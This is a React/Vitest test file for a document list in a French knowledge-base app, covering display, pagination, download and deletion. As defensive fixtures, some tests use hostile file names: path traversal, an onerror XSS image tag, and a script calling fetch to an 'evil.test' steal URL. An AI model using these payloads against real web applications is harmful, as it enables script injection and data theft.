import { render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { type Document, type DocumentPage, setCsrfToken } from '../../lib/api'
import { PROCESSING_ERROR_MESSAGES, messageFor } from '../../lib/errors'
import { apiError, callsTo, json, jsonResponse, mockFetch, noContent } from '../../test/fetch'
import { DocumentList } from './DocumentList'

const doc = (id: string, name: string, extra: Partial<Document> = {}): Document => ({
  id,
  name,
  media_type: 'pdf',
  size_bytes: 1_572_864,
  status: 'indexed',
  error_reason: null,
  page_count: 4,
  created_at: '2026-12-08T10:00:00Z',
  indexed_at: '2026-12-08T10:01:00Z',
  source: 'upload',
  ...extra,
})

const page = (items: Document[], next_before: string | null = null): DocumentPage => ({
  items,
  next_before,
  counts: {
    pending: items.filter((d) => d.status === 'pending').length,
    processing: items.filter((d) => d.status === 'processing').length,
    indexed: items.filter((d) => d.status === 'indexed').length,
    error: items.filter((d) => d.status === 'error').length,
  },
})

const LIST = 'GET /api/knowledge-bases/kb-contrats/documents'
const EDITOR = ['kb:read', 'kb:write'] as const
const READER = ['kb:read'] as const

function renderList(permissions: readonly ('kb:read' | 'kb:write' | 'kb:manage')[] = EDITOR) {
  return render(<DocumentList orgId="org-acme" kbId="kb-contrats" permissions={[...permissions]} />)
}

const table = () => screen.getByRole('table', { name: 'Documents' })
const row = (name: string) =>
  within(table()).getByRole('row', { name: new RegExp(name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')) })

beforeEach(() => setCsrfToken('csrf-carole'))
afterEach(() => {
  setCsrfToken(null)
  vi.restoreAllMocks()
})

describe('DocumentList', () => {
  it('noms hostiles affichés en texte brut', async () => {
    // AC-27: accepted as they are, shown as text, never a path nor markup.
    const names = ['../../config.pdf', '<img src=x onerror=alert(1)>.pdf']
    const spy = mockFetch({ [LIST]: json(page(names.map((n, i) => doc(`doc-${i}`, n)))) })
    const { container } = renderList()

    expect(screen.getByText('Chargement des documents…')).toBeInTheDocument()
    await screen.findByRole('table', { name: 'Documents' })
    const cells = within(table())
      .getAllByRole('row')
      .slice(1)
      .map((r) => within(r).getAllByRole('cell')[0].textContent)
    expect(cells).toEqual(names)
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    const [list] = callsTo(spy, LIST)
    expect(list.headers.get('X-Organization-Id')).toBe('org-acme')
    expect(list.query.has('before')).toBe(false)
  })

  it('contenu piégé affiché en texte brut, aucune requête', async () => {
    // AC-75: a script tag and a remote Markdown image in the name; the guard of `src/test/setup.ts`
    // fails the test if any request other than the list is made (an image, a link prefetch).
    const trapped = [
      '<script>fetch("https://evil.test/steal")</script>.md',
      '![x](https://evil.test/pixel.png) rapport.txt',
      '<a href="https://evil.test">clic</a>.html',
    ]
    const spy = mockFetch({
      [LIST]: json(page(trapped.map((n, i) => doc(`doc-${i}`, n, { media_type: 'md' })))),
    })
    const { container } = renderList()

    for (const name of trapped) expect(await screen.findByText(name)).toBeInTheDocument()
    expect(container.querySelector('img, a, script, iframe, object, embed')).toBeNull()
    expect(container.innerHTML).not.toContain('<script')
    expect(spy).toHaveBeenCalledTimes(1)
  })

  it("raison d'erreur affichée", async () => {
    mockFetch({
      [LIST]: json(
        page([
          doc('doc-long', 'Annuaire.pdf', {
            status: 'error',
            error_reason: 'too_long',
            indexed_at: null,
          }),
          doc('doc-locked', 'Paie.pdf', {
            status: 'error',
            error_reason: 'password_protected',
            indexed_at: null,
          }),
          doc('doc-new', 'Notes.txt', { status: 'pending', media_type: 'txt', indexed_at: null }),
          doc('doc-ok', 'Contrat.docx', { media_type: 'docx', size_bytes: 20_480 }),
        ]),
      ),
    })
    renderList()
    await screen.findByRole('table', { name: 'Documents' })

    expect(row('Annuaire.pdf')).toHaveTextContent('En erreur')
    expect(row('Annuaire.pdf')).toHaveTextContent(PROCESSING_ERROR_MESSAGES.too_long)
    expect(row('Paie.pdf')).toHaveTextContent(PROCESSING_ERROR_MESSAGES.password_protected)
    expect(row('Notes.txt')).toHaveTextContent('En attente')
    expect(row('Notes.txt')).toHaveTextContent('Texte brut')
    expect(row('Contrat.docx')).toHaveTextContent('Prêt')
    expect(row('Contrat.docx')).toHaveTextContent('Word (DOCX)')
    expect(row('Contrat.docx')).toHaveTextContent('20 Ko')
    // The counts of the whole base, announced when they change.
    const counts = screen.getByRole('status', { name: 'Statuts des documents' })
    expect(counts).toHaveAttribute('aria-live', 'polite')
    expect(counts).toHaveTextContent('4 documents · Prêt : 1 · En attente : 1 · En erreur : 2')
  })

  it('le nom d’un document prêt donne son fichier d’origine', async () => {
    const url = vi.spyOn(URL, 'createObjectURL').mockReturnValue('blob:x')
    const original = `${LIST}/doc-1/original`
    const spy = mockFetch({
      [LIST]: json(page([doc('doc-1', 'Bail.pdf'), doc('doc-2', 'Lu.pdf', { status: 'processing' })])),
      [original]: [() => new Response('pdf'), apiError(404, 'document_not_found')],
    })
    renderList(READER)
    await userEvent.click(await screen.findByRole('button', { name: 'Télécharger Bail.pdf' }))
    await vi.waitFor(() => expect(url).toHaveBeenCalledOnce())
    expect(callsTo(spy, original)).toHaveLength(1)
    expect(screen.queryByRole('button', { name: 'Télécharger Lu.pdf' })).not.toBeInTheDocument()

    await userEvent.click(screen.getByRole('button', { name: 'Télécharger Bail.pdf' }))
    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('document_not_found'))
  })

  it('pagination', async () => {
    const newest = [doc('doc-3', 'Trois.pdf'), doc('doc-2', 'Deux.pdf')]
    const oldest = [doc('doc-1', 'Un.pdf')]
    // `counts` cover the whole base, whatever the page.
    const { counts } = page([...newest, ...oldest])
    const spy = mockFetch({
      [LIST]: ({ query }) =>
        jsonResponse(
          query.get('before') === 'cursor-2'
            ? { ...page(oldest), counts }
            : { ...page(newest, 'cursor-2'), counts },
        ),
    })
    renderList()
    await screen.findByRole('table', { name: 'Documents' })
    expect(within(table()).getAllByRole('row')).toHaveLength(3)
    expect(screen.getByRole('button', { name: 'Documents plus récents' })).toBeDisabled()

    await userEvent.click(screen.getByRole('button', { name: 'Documents plus anciens' }))

    expect(await screen.findByRole('row', { name: /Un\.pdf/ })).toBeInTheDocument()
    expect(screen.queryByRole('row', { name: /Trois\.pdf/ })).not.toBeInTheDocument()
    expect(callsTo(spy, LIST)[1].query.get('before')).toBe('cursor-2')
    expect(screen.getByRole('button', { name: 'Documents plus anciens' })).toBeDisabled()

    await userEvent.click(screen.getByRole('button', { name: 'Documents plus récents' }))

    expect(await screen.findByRole('row', { name: /Trois\.pdf/ })).toBeInTheDocument()
    expect(callsTo(spy, LIST)[2].query.has('before')).toBe(false)
    expect(callsTo(spy, LIST)).toHaveLength(3)
  })

  it('suppression avec confirmation', async () => {
    const config = doc('doc-config', '../../config.pdf')
    const other = doc('doc-other', 'Avenant.pdf')
    const spy = mockFetch({
      [LIST]: [json(page([config, other])), json(page([other]))],
      'DELETE /api/knowledge-bases/kb-contrats/documents/doc-config': noContent(),
    })
    renderList()
    await screen.findByRole('table', { name: 'Documents' })

    const shown = vi.fn()
    Element.prototype.scrollIntoView = shown
    await userEvent.click(
      within(row('../../config.pdf')).getByRole('button', { name: 'Supprimer ../../config.pdf' }),
    )
    const confirm = screen.getByRole('alertdialog', { name: 'Supprimer ../../config.pdf' })
    expect(confirm).toHaveTextContent(
      'Le document « ../../config.pdf », son original et ses passages seront supprimés définitivement.',
    )
    // It may open under the edge of the screen, below the last row.
    expect(shown.mock.contexts).toEqual([confirm])
    await userEvent.click(within(confirm).getByRole('button', { name: 'Annuler' }))
    expect(callsTo(spy, 'DELETE /api/knowledge-bases/kb-contrats/documents/doc-config')).toHaveLength(
      0,
    )

    await userEvent.click(screen.getByRole('button', { name: 'Supprimer ../../config.pdf' }))
    await userEvent.click(screen.getByRole('button', { name: 'Confirmer la suppression' }))

    // The counts already exist before: wait for the list read again after the deletion.
    await vi.waitFor(() =>
      expect(screen.getByRole('status', { name: 'Statuts des documents' })).toHaveTextContent(
        '1 document · Prêt : 1',
      ),
    )
    expect(screen.queryByRole('row', { name: /config\.pdf/ })).not.toBeInTheDocument()
    const [removal] = callsTo(spy, 'DELETE /api/knowledge-bases/kb-contrats/documents/doc-config')
    expect(removal.headers.get('X-CSRF-Token')).toBe('csrf-carole')
    expect(removal.headers.get('X-Organization-Id')).toBe('org-acme')
    expect(row('Avenant.pdf')).toBeInTheDocument()
  })

  it('suppression refusée : message propre au code', async () => {
    const config = doc('doc-config', 'Contrat.pdf')
    mockFetch({
      [LIST]: [json(page([config])), json(page([]))],
      'DELETE /api/knowledge-bases/kb-contrats/documents/doc-config': apiError(
        404,
        'document_not_found',
      ),
    })
    renderList()
    await screen.findByRole('table', { name: 'Documents' })

    await userEvent.click(screen.getByRole('button', { name: 'Supprimer Contrat.pdf' }))
    await userEvent.click(screen.getByRole('button', { name: 'Confirmer la suppression' }))

    expect(await screen.findByRole('alert')).toHaveTextContent(messageFor('document_not_found'))
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
    // Already gone: the list is read again.
    expect(await screen.findByText('Aucun document dans cette base.')).toBeInTheDocument()
  })

  it('Lecteur : aucune suppression proposée', async () => {
    mockFetch({ [LIST]: json(page([doc('doc-1', 'Contrat.pdf')])) })
    renderList(READER)
    await screen.findByRole('table', { name: 'Documents' })

    expect(screen.queryByRole('button', { name: /Supprimer/ })).not.toBeInTheDocument()
    expect(within(table()).getAllByRole('columnheader').map((h) => h.textContent)).toEqual([
      'Nom',
      'Type',
      'Taille',
      'Statut',
      'Ajouté le',
    ])
  })

  it('état vide et erreur', async () => {
    mockFetch({ [LIST]: json(page([])) })
    const { unmount } = renderList()
    expect(await screen.findByText('Aucun document dans cette base.')).toBeInTheDocument()
    expect(screen.queryByRole('table')).not.toBeInTheDocument()
    unmount()
    vi.restoreAllMocks()

    mockFetch({ [LIST]: apiError(403, 'not_a_knowledge_base_member') })
    renderList()
    expect(await screen.findByRole('alert')).toHaveTextContent(
      messageFor('not_a_knowledge_base_member'),
    )
    expect(screen.queryByText('Raw server message.')).not.toBeInTheDocument()
  })
})
